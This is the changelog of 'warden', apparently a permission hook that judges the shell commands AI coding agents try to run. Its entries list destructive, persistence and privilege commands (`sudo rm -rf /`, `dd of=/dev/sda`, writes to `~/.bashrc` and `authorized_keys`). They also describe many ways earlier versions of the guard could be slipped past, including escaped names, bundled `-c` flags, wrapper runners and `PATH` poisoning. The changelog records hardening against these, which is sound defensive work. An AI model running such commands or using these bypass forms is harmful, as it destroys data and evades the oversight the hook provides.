# Changelog

## [Unreleased]

### Added

- **defaults**: allow `man` without prompting; it still asks for a custom pager, browser or config file, including one set through `MANPAGER` or `MANOPT`
- **evaluator**: allow common local `rsync` previews and copies to new paths or empty directories under the working or temp directory
- **evaluator**: allow syntax checks and read-only queries with `dash`, `php -n` and `luac`, formatting previews with `gofmt` and `shfmt`, and selected `pmset -g` queries without prompting
- **processes**: show target names, ages, parents and signals in kill prompts, allow literal `kill -0` checks, and stop disposable commands automatically with `warden probe`
- **cli**: new `warden snippet <command> [<subcommand>]` prints the yaml that allows a command

### Changed

- **rule-merge**: a user `default: allow` no longer loosens a built-in rule; use `override: true` (the /warden:allow and suggest snippets now include it)
- **rule-merge**: a user or project `default: deny` or `ask` now also applies to the built-in allow patterns of that command; add your own allow pattern for an exception
- **evaluator**: a rule default that denies now says "blocked by rule" instead of "needs review"
- **scanner**: more interpreter commands now ask: a Python, JavaScript or Perl script that uses a module, name or construct warden does not know (`import requests`), an interpreter flag it does not know (`python3 -i`, `node --require`), a script file whose directory is unclear after a `cd`, `python -m` with `timeit`, `pdb`, `cProfile`, `doctest` or `pydoc`, and the variables `RUBYOPT`, `RUBYLIB`, `PERL5LIB`, `PYTHONHOME`, `NODE_OPTIONS` (unless every flag in it is known to be harmless) and the `NAME+=` form of every dangerous variable

### Fixed

- **allow**: /warden:allow takes its yaml from `warden snippet`, checks that the command is then allowed, and undoes a change that does nothing
- **suggest**: when a rule in a project's `.claude/warden.yaml` stops a command, say so and point to a place that can change it, instead of advice that cannot lift the rule
- **suggest**: `warden suggest` no longer proposes an allow-all rule for a command that was seen with a flag first; it prints a review comment instead
- **scanner**: ask for scripts that were allowed although they can hide or start other code: TypeScript with a `/` behind a type (`1 as Array<number> / ...`), Perl that can change `@ARGV`, uses `->`, a second index (`$x[0][1]`) or a typeglob (also behind a file handle, as in `print $x *name`), `fs.readFile`, `fs.readFileSync` and `fs.promises.readFile` with an options object (its `flag` can empty the file), JavaScript that reads a stack frame (`getThis`) or an attribute such as `.vm` or `.worker_threads`, Python that uses `platform` for anything but `python_version`, calls `uuid.uuid1()` or `.copy` with an argument (`Path.copy` writes files), holds a `case` clause (its pattern can read any attribute) or a word in front of an import (`lazy from x import y`), or uses `sys.path` outside `print`, `len` and a literal `.join`, a script path with `..` that goes through a link to a different file; a stricter user rule for the interpreter now also wins when a script file cannot be read, for a Python module that is not on the built-in list (`python3 -m evil`) and for `perl -i`
- **evaluator**: ask when the input of `xargs` can change what an interpreter runs: any Perl command, an inline text for Node, Ruby or PHP (`xargs node -e "..."`), `node --test`, or a placeholder in the script (`xargs -I{} python3 -c "print({})"`); `--replace`, `--eof` and `--max-lines` without `=` no longer hide the command behind them
- **evaluator**: deny a command line that contains a denied command even when an earlier part only needs a question, as in `echo $(unknowncmd); sudo ls`, or when it also touches a private root, as in `sudo ls ~/vault`; neither question hides the deny any more
- **evaluator**: a denied command behind a wrapper stays denied when the line also writes to a shell startup file, as in `timeout 5 sudo ls >> ~/.bashrc`
- **evaluator**: ask when the body of `<shell> -c "..."` cannot be parsed or is nested too deep to check, also when the shell is in `alwaysAllow`
- **evaluator**: apply the same check to a `<shell> -c "..."` body behind `find -exec`, `fd -x`, `uv run`, `docker exec` or a shell with an unknown path, and deny an unreadable body behind xargs, env, timeout and similar wrappers when your config denies the shell
- **remote-exec**: judge the whole `fly ssh console -C "..."` string for a trusted app, so a denied command in a substitution is denied, and a redirect into a shell startup file, a dangerous environment variable or a string that cannot be parsed asks instead of being allowed; when the string is one command, a relative path is judged by its file name (`./ls` as `ls`, so an unknown `./deploy.sh` asks) and is no longer allowed as a local binary, because the local file system says nothing about the app
- **remote-exec**: judge every spelling of the `fly ssh console` command flag for a trusted app (`--command="..."`, `-C"..."`, `-C="..."` and grouped short flags such as `-sC "..."`), so a denied command in it is denied instead of allowed; a command string that sets `PATH` before one command no longer gets an automatic allow
- **processes**: ask when probe arguments are unresolved, check shell access inside probes, and warn about broad and wrapped signal targets
- **private-paths**: use one limit per call (64 distinct directories, 16384 checks), so a large command or one with many paths through symlinks is answered before the hook times out, with the reason "too many paths to check against the private roots"; a command substitution, also one in the redirect of a compound command, is judged from the directories passed before it, and a long argument list with no `cd` no longer asks early; a private-path deny is given before the rules run, and a command with many variable assignments no longer runs past the hook timeout
- **cli**: eval, validate and diagnose now reject --cwd without a value, as suggest does
- **cli**: correct the suggest exit codes in --help
- **suggest**: print the audit log path that was read, and correct review-decisions, which pointed at an ignored project auditPath
- **output**: remove em dashes from validate, suggest, diagnose and hook messages
- **suggest**: report an unreadable audit log path in one line instead of a stack trace
- **copilot**: honour WARDEN_UNATTENDED and write Copilot decisions to the audit log
- **diagnose**: use the first live entry of the plugin registry instead of only the first entry
- **review-decisions**: include yolo runs and ignore nested allow details when looking for dangerous allows
- **package**: ship the slash commands in the npm package
- **parser**: refuse command nesting deeper than 200 levels before parsing, and deny fatal errors when running unattended
- **parser**: a too-deep command is now denied, not allowed or passed through, under session yolo, `bypassPermissions` and `WARDEN_YOLO`; a command that cannot be parsed now asks under session yolo instead of being allowed (denied when unattended), and still gets no answer from warden under `bypassPermissions` and `WARDEN_YOLO`; in normal mode both ask, or are denied when unattended; the depth cap and the parse check also cover a nested `<shell> -c "..."` body, a shell body behind a wrapper (`xargs`, `timeout`, `nohup`, `env` and similar) and a command substitution, and an unquoted `#` comment's brackets no longer count toward the depth cap; the check also covers a wrapper that a user `alwaysAllow`, a target policy or the startup-file guard answers first
- **parser**: a command whose outer redirects or variable prefixes would be copied onto inner commands more than 16384 times is refused instead of crashing the hook, and a redirect on `sh -c "..."` is now checked
- **parser**: a command substitution inside an env-prefixed `sh -c` body with no command of its own is now evaluated
- **private-paths**: after a directory change warden cannot follow, a bare file name given to a file-reading command (cat, head, grep and others) now asks
- **suggest**: the `/warden:allow` and `warden suggest` "allow one subcommand" snippets no longer write `default: ask` for a built-in-ruled command, since that now capped every built-in allow pattern of that command; delete any `default: ask` line from a rule pasted from an earlier version of these snippets
- **copilot**: hide reason text from a project config in the Copilot hook and in warden eval, as the Claude hook already does
- **hooks**: long or repeated commands no longer produce truncated JSON or repeated reason lines, and a deny still blocks if writing the answer fails
- **hooks**: an unattended run now denies hook input over the size limit instead of asking
- **yolo**: reject a zero, negative, fractional, unknown-unit, over-one-day, or omitted duration instead of enabling a full session or failing silently; use `:session` to request an unlimited session explicitly
- **config**: find the project warden.yaml from a subdirectory of the project, up to the repository root
- **private-paths**: treat a name longer than the file system limit as a missing path instead of denying the command
- **rules**: a user or project rule for a built-in always-allowed command (cat, ls) now takes effect
- **suggest**: the "allow only <cmd> <sub>" snippet now matches the subcommand in first position only
- **suggest**: deny advice now names the real cause, so following it unblocks argPattern denies and tells the user to remove their own alwaysDeny entry
- **suggest**: a deny message says "add to ~/.claude/warden.yaml" only when it has yaml to paste, names only the commands that yaml covers, and prints it last so it can be pasted as is
- **config**: while the user warden.yaml fails to parse, allow decisions become ask and the hook says why, instead of silently dropping the user's rules; an explicit top-level `null`/`~` document now counts as a parse failure too, instead of being silently treated as no config at all
- **suggest**: list denied and asked runs of the same command as separate groups
- **suggest**: say "groups" instead of "commands" in the summary line, since a split command now counts twice
- **private-paths**: walk long command chains in linear time so the hook answers inside its timeout
- **copilot**: the shipped hook file now points at the scoped package path, so it starts after an npm install
- **audit**: expand a leading ~ or $HOME in auditPath so entries are written instead of dropped
- **codex**: the exported rules no longer allow commands that the hook asks about for some arguments (including names like `!` that the hook sees as an empty command), and glob denies like mkfs.* are expanded
- **script-scanner**: scan long TypeScript type annotations in linear time so the hook stays under its timeout
- **script-scanner**: scan long Python and Perl assignments in linear time, and ask when one command line holds more than 262144 characters of script text, so the hook stays under its timeout
- **script-scanner**: stop scanning scripts above 32 KB (they ask) and scan the rest in linear time, so the hook stays under its timeout
- **validate**: warn when a project config entry cannot widen permissions, and point allow advice at the user config; this now also covers an individually allow-leaning `argPatterns[]` entry and a `decision: allow` `targetPolicies[]` entry, and a dropped `trustedContextOverrides` entry is now reported with that section's path prefix instead of looking top-level
- **defaults**: `rm` with zero static operands (`xargs rm`, `find . -exec rm {} \;`) now asks instead of auto-allowing as "a small number of files"
- **defaults**: `curl` now asks before a file-upload flag (`-d@`, `-F…=@`, `-T`) or `-K`/`--config` (an arbitrary options file that can itself embed an upload flag), instead of always allowing
- **defaults**: `git -c <key>=` now asks for keys that run a program (`core.pager`, `core.editor`, `core.sshCommand`, `core.fsmonitor`, `alias.*`, `credential.helper`, `diff.external`)
- **evaluator**: a write-redirect into a shell startup or auth file (`~/.bashrc`, `~/.zshrc`, `~/.profile`, `~/.bash_profile`, `~/.zprofile`, `~/.ssh/authorized_keys`, `~/.config/fish/config.fish`) now asks regardless of which command writes it, including alwaysAllow commands like `echo`
- **defaults**: `tar` moved off alwaysAllow; it now asks before `--to-command=`, `-I`/`--use-compress-program=` (external filter program, including a bundled short-flag cluster containing `I`), and `--checkpoint-action=exec=`
- **defaults**: `zip`, `sort`, `nmap`, `dc` moved off alwaysAllow; each now asks before its program-launching flag (`zip -TT`, `sort --compress-program=`, `nmap --script=`, `dc !`)
- **copilot**: answer ask when the hook cannot read a bash call, and accept object toolArgs and any case of the bash tool name
- **defaults**: `rg` and `fzf` moved off alwaysAllow; `rg` asks before `--pre`, `fzf` asks before `--preview` or a `KEY:ACTION(` bind (deliberately over-broad: catches every bind form, not only `execute(`)
- **defaults**: `xcrun` and `xcodebuild` moved off alwaysAllow to default `ask` (they launch arbitrary developer tools / build-phase scripts), keeping only a narrow set of read-only query flags allowed
- **defaults**: `nvm`/`fnm`/`rbenv`/`pyenv` now ask on `exec`/`run`; `hash` asks on `-p`; `alias` and `set` now ask when defining/assigning rather than merely listing, instead of being fully alwaysAllow'd
- **defaults**: `sysctl` asks on `-w` (writes kernel parameters), `mdutil` asks on `-i`/`-E` (changes/erases the Spotlight index), `localedef` asks when compiling locale data, instead of being fully alwaysAllow'd
- **defaults**: the ImageMagick family (`magick`, `convert`, `mogrify`, `composite`, `montage`, `compare`, `conjure`, `stream`, `identify`) now asks when an operand uses a dangerous coder URI (`msl:`, `ephemeral:`, `https?:`, `ftp:`, `shtml:`, `text:`, `mvg:`, or a leading `|`), instead of being fully alwaysAllow'd
- **defaults**: `plutil`, `iconv`, `sips` now ask when their output flag (`-o`, or `--out` for `sips`) targets a shell startup/auth persistence path, instead of being fully alwaysAllow'd
- **env-danger**: `LESSOPEN`/`LESSCLOSE` added to the dangerous-env-prefix list, so `LESSOPEN="|x" less f` asks instead of allowing via `less`'s alwaysAllow entry
- **defaults**: `xcrun`/`xcodebuild`'s read-only allow flags now anchor to the first argument, so `xcrun ./x --version` (a different program consuming the flag) asks instead of allowing
- **defaults**: `curl` now catches bundled short-flag forms (`-sd @file`), `--json @file`, and `--data-urlencode name@file`, which previously slipped past the upload-flag gate
- **defaults**: `git -c` now asks on the glued form (`-ccore.pager=x`) and on `--config-env=core.pager=...`, closing two bypasses of the program-launching-key gate
- **defaults**: `fzf`'s bind-flag gate now catches `[]`/`{}`/`<>`/`~` delimiters, not only `(...)`
- **env-danger**: `FZF_DEFAULT_OPTS`, `FZF_DEFAULT_COMMAND`, `RIPGREP_CONFIG_PATH` added to the dangerous-env-prefix list
- **defaults**: `sort -o` and `nmap -oN/-oX/-oS/-oG` now ask when the output path targets a shell startup/auth persistence file, matching the existing `plutil`/`iconv`/`sips` guard
- **defaults**: `tar --checkpoint-action exec=` (separate-token form) now asks, matching the existing `--checkpoint-action=exec=` glued-form gate
- **evaluator**: the persistence-write layer now checks the write-redirect target itself against `targetPolicies`, and returns a matching path-deny directly instead of deferring with `null` (which let an intervening `alwaysAllow` command win the decision first)
- **evaluator**: the persistence-write layer now defers to an existing command-rule deny (e.g. `git -c core.hooksPath=`) instead of preempting it with a weaker `ask`
- **private-paths**: `rg`/`grep` now recognize `-e`/`--regexp`/`--file` as pattern-supplying, a missing directory supplied as a search root still suppresses the implicit-cwd fallback (previously only an existing one did), bundled grep short flags (`-rf`, `-rn`) are parsed like their separate forms, and `--files` is no longer missed when it appears after a literal `--`
- **private-paths**: `rg`/`grep` no longer fail open on a long value flag outside the recognized vocabulary (`--type`, `--max-count`, `--context`/`--after-context`/`--before-context`, `--replace`, `--threads`, `--max-depth`); `--files` is detected only at an actual flag position instead of anywhere in the args, so it can't be misread from another flag's value; `tree`/`find`/`ls` keep their existence-filtered fallback check instead of inheriting `rg`/`fd`/`grep`'s length-based one
- **private-paths**: `rg`, `fd` and `grep -r` run above a private root now ask when a flag takes the next word as its value (`rg -nA 3 pat`, `rg --color never pat`, `fd -He md pat`) or when warden does not know the flag, instead of reading the pattern as a search folder and allowing; `rg --files -l <pattern>`, `fd -C<private dir>` and `fd -C <dir> <pattern> <path that leads into a private root>` now ask too
- **evaluator**: a user's own matching `allow` argPattern exception now survives a same-command project `ask`/`deny` pattern (previously the project pattern could fall back to the rule's `default` and discard the user's exception outright)
- **audit**: bound the size of one audit line and rotate the log under a lock, so parallel hooks no longer lose the history
- **private-paths**: an absolute Glob pattern that does not reach a private root no longer asks because the session cwd is above one
- **evaluator**: allow `sh -n` and `bash -n` syntax checks without prompting for permission to run the script

## [0.14.3] - 2026-12-27

### Fixed

- **evaluator**: a search like ``rg "a|`review`"`` no longer prompts; bash runs backticks inside double quotes, so the hook refuses at once and tells the agent how to quote them
- **defaults**: allow `break`, `continue`, `exit` and `return`, so a polling loop that ends with one no longer asks

## [0.14.2] - 2026-12-10

### Added

- **private-paths**: ask before any tool reads a configured private root
- **ci**: fail CI when the committed `dist/` bundles are stale relative to a fresh `pnpm run build`
- **project-cli**: classify a bare, PATH-resolved command as project-owned when its real path is contained inside the current project's VCS root; ask by default, or auto-allow with `projectCliDefault: allow` (user-scope only); `warden suggest` groups recurring project-cli asks into one aggregate hint instead of per-command snippets

### Changed

- **project-cli**: detection uses plain project-root containment; the planned install-prefix handling (`pyvenv.cfg` venv chase, mise-shim chase, `CARGO_TARGET_DIR`) is descoped
- **remote-exec**: ssh, docker exec, kubectl exec, sprite exec, and fly ssh console now share one target-walking primitive (`walkToTarget`) instead of five hand-written argv loops; no behavior change

### Fixed

- **parser**: a subshell whose first word holds a slash (`(A=/b; sudo reboot)`, `(/sbin/reboot)`, `true&&(/sbin/reboot)`) is evaluated command by command again; before, it was read as one path word and auto-allowed as a local binary. Only route-group paths such as `app/(auth)/page.tsx` are still quoted
- **subcommand-runner**: a `find -exec` clause now ends at the usual escaped `\;` (and `\+`), so `find . -exec true \; -exec sudo reboot \;` denies instead of reading the second clause as arguments of the first and allowing; every clause is judged before an earlier ask, `-delete` or `-ok` can hide a later deny
- **subcommand-runner**: a runner-wrapped shell from `/bin` or `/usr/bin` (`timeout 5 /bin/bash -c "sudo ls"`) keeps the inner deny again, instead of degrading to ask; a shell at any other path still asks
- **rule-merge**: a user and a project `trustedContextOverrides` rule for the same command now both apply (patterns merged, most restrictive default kept), instead of one dropping the other whole; a project deny pattern can no longer vanish beside a user `default: allow`
- **rule-merge**: a project rule can no longer weaken `defaultDecision: deny` to ask for an otherwise unknown command
- **suggest**: a wrapper whose inner chain mixes project and other reasons (`timeout 5 sh -c "…"`) now hides the project text in the hook message too
- **private-paths**: a command after a `cd` that may not run (`false && cd /tmp; rg secret`, `(cd /tmp); rg secret`) is judged from every directory the chain passed through, so it asks again when the session cwd is above a private root
- **private-paths**: an fd `--search-path=DIR` or `--base-directory=DIR` that names an ancestor of a private root now asks, as the separate-token form does
- **private-paths**: after a `cd` warden cannot follow, a relative executable path (`./bin/tool`) asks, like a relative operand
- **private-paths**: a dangling symlink whose stored target has `..` after a symlinked component is resolved as the kernel does, so a missing file inside a root is no longer classified outside; an unexpected lookup error now reaches the fail-closed handler instead of yielding "outside"
- **parser**: a backslash-escaped command name (`\sudo ls`, `s\udo ls`, `timeout 5 \sudo ls`) is judged by the name the shell runs, so it denies like `sudo` instead of asking as an unknown command
- **defaults**: `fd -x`/`--exec`/`-X`/`--exec-batch` no longer runs any command unchecked; `fd` left the always-allow list and its exec command is judged like `find -exec` (`fd . -x sudo reboot` denies)
- **parser**: a backslash-escaped argument is judged as the word the shell passes. `git push --\force` was allowed and now asks; `find . -exe\c sudo reboot \;` and `fd . -\x sudo reboot` were allowed and now deny
- **evaluator**: a variable assigned later in the chain no longer counts for an earlier command. `rm -rf $HOME && HOME=/tmp/x` was allowed as chain-local cleanup and now asks; the write-scope fence and the private-path guard expand a `cd $D` or `> $D/f` with the value in force at that command
- **rule-merge**: a user argPattern with no `decision` now asks with a config warning; before, it evaluated as allow
- **subcommand-runner**: `watch`'s single-quoted shell body (e.g. `watch 'dd if=/dev/zero of=/dev/sda'`) no longer falsely asks because of its own `=`-shaped arguments; a benign command like `watch -n 2 'ls --color=auto'` now allows instead of asking
- **subcommand-runner**: `timeout`'s DURATION argument now accepts GNU's full strtod-like shape (hex floats, `inf`/`infinity`/`nan`, leading whitespace, lowercase unit suffix) and always resolves the slot, so a malformed or unrecognized duration asks instead of letting the next token be misjudged as the wrapped command
- **args**: a path-qualified command reaching a runner wrapper (`timeout`, `nohup`, `xargs`, `find -exec`, etc.) now normalizes to its basename, so `alwaysDeny` rules like `sudo` match `/usr/bin/sudo` the same way they match a bare `sudo`
- **defaults**: `mkfs.*` filesystem-formatting tools (`mkfs.ext4`, `mkfs.xfs`, etc.) are now denied by default, not just bare `mkfs`
- **subcommand-runner**: runner-wrapped shell `-c` invocations now recognize bundled and flag-prefixed carriers (`-lc`, `--rcfile FILE -c`, `--init-file FILE -c`, `-o posix -c`), matching the parser's own top-level recognition, instead of only a bare leading `-c`
- **subcommand-runner**: `command -v NAME` and `command -V NAME` always allow, since they only look up or describe a command and never execute it
- **rule-merge**: the rm auto-allow layers now check every config layer's matching rule, not just the first one, so a project `rm` rule can no longer hide a user or built-in deny
- **rule-merge**: an argPattern with no `match` is dropped with a warning instead of crashing evaluation into a fail-open `ask`
- **project-cli**: a command/chain that assigns or exports `PATH`, or runs `hash`, no longer qualifies for project-CLI auto-classification, closing a bypass where the resolver trusted a poisoned `PATH`; the project-CLI layer also now runs after built-in rules and specialized evaluators (script-safety scanning, remote-exec, subcommand runners), so they always win over project-CLI classification
- **evaluator**: a poisoned `PATH` (via `PATH=`, `export PATH=`/`PATH+=`, `unset PATH`, `hash`/`command hash -p`) no longer resets when a wrapper (`xargs`, `env`, `timeout`, `uv run`, `find -exec`, `command`, etc.) re-evaluates its wrapped command, closing a bypass where project-CLI auto-classification still fired on the inner command
- **evaluator**: a poisoned `PATH` also taints command substitutions (`PATH=/x; echo $(mytool)`) and changes made through the `command` builtin (`command unset PATH`, `command -p hash -p …`), so project-CLI classification no longer fires there
- **args**: a capturable flag with no trailing value at the end of argv (`kubectl exec --context trusted --context`, `sprite -s trusted -s`, `fly ssh console -a trusted -a`) no longer keeps an earlier captured value
- **project-cli**: `isExecutableForUser` now checks the process's supplementary groups, not just its primary gid, so a file executable only via a supplementary group is correctly classified executable
- **suggest**: the project-CLI hint now names only `~/.claude/warden.yaml`, since project-scoped config rejects `projectCliDefault`
- **rule-merge**: the cross-layer `default` and argPattern merge now picks the most restrictive decision (deny > ask > allow) across layers, instead of the first matching layer's
- **rule-merge**: a project rule with no `default` is kept (stripped to its deny/ask parts) instead of being dropped entirely, so it can no longer silently widen trust by vanishing
- **rule-merge**: project `targetPolicies` entries lose their `commands` field, with a warning, so they can no longer widen the policy's scope
- **targets**: a path policy on `/` now matches every absolute path, instead of matching nothing
- **suggest**: a project-authored rule or argPattern reason no longer reaches the hook's ask/deny message; it shows fixed text (`project rule for <command>`) instead
- **private-paths**: a failure while selecting the decision for a confirmed private-root hit now denies fail-closed instead of degrading to a prompt (which `bypassPermissions` never shows)
- **private-paths**: `rg -f pats.txt` and `grep -r -f pats.txt` no longer treat the pattern file as a search root, so they ask again instead of being allowed whenever the pattern file happens to exist
- **private-paths**: a write through a dangling symlink that points into a private root is classified as inside again, instead of failing open
- **private-paths**: a wildcard-free `Glob` pattern is now classified by its full path, so an exact path whose final component is a symlink into a private root is caught and an ordinary sibling under an above-the-root parent is no longer intercepted
- **private-paths**: `fd --search-path=DIR` and `--base-directory=DIR` record the inline value as the search root instead of consuming the following token
- **private-paths**: the MCP input walk enforces its node budget while enumerating children, so a very wide input cannot allocate unbounded work before the cap fires
- **private-paths**: a chain that changes directory before reading is now judged from the directory in force at the read, so `cd ~ && rg secret`, `cd $HOME && rg secret`, `cd && rg x` and a relative `cd ..` above a private root ask instead of being allowed; a directory change warden cannot follow (`cd -`, `popd`, an unset variable) now fails closed on recursive searches and relative path operands
- **remote-exec**: `kubectl --context=a=b` and `sprite --sprite=a=b` now name the context `a=b`, as the tools do, instead of matching a trusted `a`
- **parser**: a shell `-c` bundled with other flags in any order (`bash -ce "sudo …"`, `sh -cl`, `bash -co posix`, `bash -O extglob -c`) is now evaluated as the inner command; before, `bash -ce "sudo rm -rf /"` was allowed
- **remote-exec**: fly `-C`/`--command` and sprite `-s`/`--sprite` now key the shared walker's capture under one canonical slot, so the last occurrence wins across spelling again (`fly ssh console -a app -C "ls" --command "sudo reboot"` now evaluates "sudo reboot", not "ls")
- **remote-exec**: fly's `--app=value` recognition moved into the shared walker so it respects `--` and a preceding value-taking flag's own value, instead of a pre-pass that mangled both
- **remote-exec**: a sprite invocation with no `exec`/`x`/`console`/`c` subcommand (flags only) is treated as interactive again, instead of falling through to normal command rules
- **parser**: recognize `-c` bundled into a short flag group (`bash -lc`, `sh -ec`) or appearing after a leading long flag (`bash --norc -c`), recursing into the real inner command instead of misreading it as a nonexistent script path
- **parser**: surface a command substitution in an arithmetic for-loop header (`for (( i=0; i<$(cmd); i++ ))`) as incomplete, so it asks instead of being silently allowed
- **parser**: surface a command substitution nested inside an arithmetic expansion (`$(( $(cmd) ))` or `` $(( `cmd` )) ``) as incomplete, so it now asks instead of silently dropping the inner command
- **warden**: close `alwaysDeny` bypass via transparent command runners (`command`, `env`, `time`, `timeout`, `nohup`, `nice`, `watch`). Wrapping `sudo`/`dd`/other always-denied commands behind these runners now resolves by the wrapped command's own verdict instead of a blanket allow
- **cli**: `warden suggest` now reports a clear error when `--top`, `--since`, or `--cwd` is given as the last argument with no value, instead of silently ignoring the flag
- **review-decisions**: `/review-decisions`'s allow-danger scan now reads the configured `auditPath` and its rotated `.1` log instead of the hardcoded default path
- **suggest**: now emits per-subcommand snippets instead of an over-broad command-level allow for mixed bare/subcommand histories, and keeps the bare rule-gated manual-review comment alongside subcommand fragments
- **diagnose**: `audit-writable` now validates the resolved audit target file itself, not just its parent directory — an unwritable or non-regular-file audit target now fails instead of passing
- **diagnose**: `hook-registration`/`binary`/`version-sync` now prefer the executing Warden tree over an unrelated installed plugin cache when run from a dev checkout, and report `unknown` (not a silent dev-mode fallback) when the plugin registry has a stale entry
- **diagnose**: `native-permissions` now reports every unparseable settings file (not just the last) and still surfaces deny/ask shadowing entries discovered in the other, successfully-parsed files
- **diagnose**: `hook-registration` now requires `type: command` and rejects near-miss binary targets like `dist/index.cjs.bak`
- **diagnose**: `version-sync` now requires the package/plugin version stamps and classifies missing files or a non-string `version` field as `unknown` instead of silently omitting them
- **diagnose**: `version-sync` now reports `unknown` (not `skip`) when a resolved installed plugin root is missing its `package.json` stamp, and still surfaces parse errors in the other stamp files instead of hiding them behind the early return
- **diagnose**: `audit-writable` now also checks the audit directory's search (execute) permission, not just write permission, so a directory that is writable but not searchable now fails instead of silently reporting pass
- **diagnose**: an installed plugin copy now reports itself as "installed plugin" and suggests reinstalling, instead of calling itself a dev checkout and suggesting `pnpm run build`
- **parser**: a bare `< f` input redirect and a `$(< f)` subshell read now ask when the target is a private path, matching the existing named-command case
- **private-paths**: a recursive search (`rg`/`grep`/`fd`) no longer miscounts a value-taking flag's argument as a root, closing a false-negative in the implicit-cwd fallback
- **private-paths**: `classifyPath` now resolves the longest existing ancestor through a symlink before appending a missing tail, so a `..` after a symlinked directory component no longer escapes detection
- **private-paths**: a Glob pattern's literal prefix is now cut at the last complete directory segment instead of mid-segment at the first glob character
- **private-paths**: a relative Glob pattern or relative MCP path argument now resolves against `cwd` instead of being skipped outright
- **private-paths**: the MCP input walk is now iterative with a depth and node cap, so it can no longer crash the hook process; a thrown error from the private-path check now denies (fail-closed) instead of asking, when private-path config is active
- **private-paths**: deny a private-path hit under `bypassPermissions` instead of returning an ask that is never shown

## [0.14.1] - 2026-10-12

### Changed

- **write-scope**: treat `docs/dev/tmp/` as the repository-local disposable
  write root after retiring `dev/local/`.

## [0.14.0] - 2026-08-26

### Added

- **hook**: autopilot write-scope fence for Bash. When `CLAUDE_UNATTENDED=1` is set (the autopilot loop exports it), any Bash command whose write target resolves outside the session scope is denied. Covered write vectors: shell redirects (`>`, `>>`, `>|`, `&>`, `<>`, fd-numbered forms, compound-statement and `bash -c` redirects, and a bare `> file` unbash otherwise drops); every operand of `tee`/`mkdir`/`touch`/`rm`/`rmdir`; both source and destination of `mv` (source is removed) and `ln` (a link can point out of scope); the destination of `cp`/`install`; the files of `sed -i` (BSD/GNU/attached/empty-script forms); and `dd of=`. Transparent wrappers (`env`, `command`, `timeout`, `nohup`, `nice`, `stdbuf`, ...) are peeled before classification; `touch -r`/`-t`/`-d` and other value-flags are excluded; `--` is honoured. The scope is the session repo (nearest ancestor holding `dev/local/autopilot`), its `dev/local`, `$TMPDIR`, `/tmp`, and `_AUTOPILOT_WRITE_SCOPE_EXTRA` roots, all resolved with a symlink-following realpath (dangling leaf included) and `$HOME` and above excluded; the same contract as `~/.claude/hooks/enforce_write_scope.py`, which gates the edit tools. The fence tracks `cd`/`pushd` itself across `&&`, `;`, and newlines (the parser only carries cwd across `&&`) so a relative write cannot re-anchor; it expands `$VAR` from in-command assignments before the environment; and it fails closed on anything it cannot resolve to a concrete path (`$(...)`, unset variable, `~user`, or a `cd` it could not follow). It runs ahead of `WARDEN_YOLO`, `bypassPermissions`, and `alwaysAllow`, so nothing lifts it for the session; reads are untouched; `_AUTOPILOT_WRITE_SCOPE=off` disarms it for one batch and says so on stderr. See the new "Write-Scope Fence" guide page for the covered vectors and the named gaps (interpreter scripts, `git -C`, archive/sync tools, staged `/tmp/x.sh` bodies, runtime-substituted find/xargs operands, glob-through-symlink)
- **parser**: `ParsedCommand.writeRedirects` lists the files a command's redirects write (fd duplications excluded), on the command itself, on every command under a compound-statement redirect, through `sh -c` wrappers and script invocations, and as a synthetic command for a bare command-less redirect

### Changed

- **subcommand-runner**: `uv run`, `xargs`, and `find -exec` inner commands are now evaluated against the session cwd (threaded through), so the write-scope fence judges them against the right root set

### Fixed

- **release**: releasing warden no longer overwrites every other plugin's version in the buvis/claude-plugins marketplace. The release script stamped all entries with warden's version (this caused the clobbers on v0.11.1, v0.12.0, v0.13.0); it now updates only warden's entry and aborts the push if any other entry changed

## [0.13.0] - 2026-07-01

### Added

- **cli**: new `warden diagnose` subcommand (alias `doctor`) — checks the full decision chain between Claude and Warden (native-permission shadowing in `settings.json`, plugin hook registration, the `dist/index.cjs` binary, config health, audit-log writability, an in-process pipeline probe, and version-stamp drift) and reports each link with a concrete fix. Exits 1 when any check fails or cannot be inspected, 0 when the setup is healthy. Supports `--cwd` and `--json`
- **command**: new `/warden:diagnose` slash command that runs `warden diagnose --json` and walks through each failing link with its fix
- **cli**: new `warden validate` subcommand — checks the user and project `warden.yaml` for unknown keys (with edit-distance "did you mean" suggestions), invalid values, deprecations, and parse errors; exits 1 when any problem is found, 0 when clean. Supports `--cwd` and `--json`. Config problems are now also collected during normal config loading instead of being silently dropped, so a typo'd `alwaysDeny`/`alwaysAllow` no longer fails silent
- **hook**: the SessionStart guidance now ends with a bounded config-health note when `warden.yaml` has problems — a one-line count plus the first warning and a `warden validate` pointer, so a typo'd config surfaces in the next session instead of staying invisible in quiet hook mode. Suppressed when `sessionGuidance: false`
- **cli**: new `warden suggest` subcommand — reads the audit log and prints the most frequent recurring ask/deny commands with suggested `warden.yaml` additions. Safety-first: only un-gated asks become allow snippets; rule-gated, denied, or specially-evaluated commands are flagged `# review manually` instead. Supports `--json`, `--top N`, `--since <dur>`, and `--cwd`
- **script-scanner**: widened deletion/danger detection — Python `pathlib` `.unlink()`/`.rmdir()`, `importlib`, `os.replace()`, `shutil.move()`, and non-recursive JS `fs.rm`/`fs.rmSync`/`fs.rmdir`/`fs.rmdirSync` now classify as cautious/dangerous, so these scripts prompt instead of being silently allowed
- **script-eval**: a heredoc-fed interpreter body (`python3 <<'EOF' … EOF`, and node/perl/ruby/php) is now scanned with the same four-verdict pipeline as inline `-c`/`-e` instead of always prompting — a safe-shape body with a quoted delimiter (python/node/perl) auto-allows, while unknown/dangerous bodies still ask. An unquoted-delimiter body containing shell expansion (`$` or backtick) always asks (the scanned text is not the executed text), and a user `default: deny` rule still wins
